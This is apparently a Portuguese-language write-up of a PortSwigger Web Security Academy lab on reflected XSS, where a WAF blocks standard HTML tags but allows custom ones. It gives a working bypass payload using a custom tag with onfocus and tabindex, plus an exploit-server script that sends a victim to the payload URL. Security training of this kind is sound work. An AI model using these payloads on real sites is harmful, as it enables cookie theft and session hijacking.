# Lab 18 — Reflected XSS into HTML context with all tags blocked except custom ones

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/cross-site-scripting/contexts/lab-html-context-with-all-standard-tags-blocked  
**Categoria:** XSS

## Objetivo
Executar `alert(document.cookie)` usando uma tag HTML personalizada quando todas as tags padrão estão bloqueadas.

## Vulnerabilidade
O WAF bloqueia todas as tags HTML padrão (`<img>`, `<script>`, `<svg>`, `<body>`, etc.), mas não possui lista de bloqueio para tags customizadas (não definidas no padrão HTML). Navegadores modernos aceitam tags com nomes arbitrários e permitem o uso de atributos de evento e `tabindex` nelas.

## Passos para resolver
1. Tente tags comuns — todas retornam 400 (bloqueadas)
2. Tente uma tag customizada como `<xss>` — retorna 200 (permitida)
3. Construa o payload usando a tag customizada com `id`, `tabindex` e `onfocus`
4. Use o fragmento `#x` na URL para fazer o navegador focar automaticamente no elemento

## Payload
```
<xss id=x onfocus=alert(document.cookie) tabindex=1>#x
```

**URL completa:**
```
https://[LAB-ID].web-security-academy.net/?search=<xss id=x onfocus=alert(document.cookie) tabindex=1>#x
```

**Payload para o exploit server (para entregar à vítima):**
```html
<script>
location = 'https://[LAB-ID].web-security-academy.net/?search=<xss+id=x+onfocus=alert(document.cookie)+tabindex=1>#x';
</script>
```

## Por que funciona
- A tag `<xss>` não está na lista de bloqueio do WAF (não é uma tag HTML padrão)
- `tabindex=1` torna o elemento focalizável pelo navegador
- `id=x` permite referenciar o elemento pelo fragmento `#x` na URL
- O fragmento `#x` no final da URL instrui o navegador a rolar até e focar o elemento com `id=x`
- Ao receber foco automaticamente, o evento `onfocus` dispara `alert(document.cookie)`
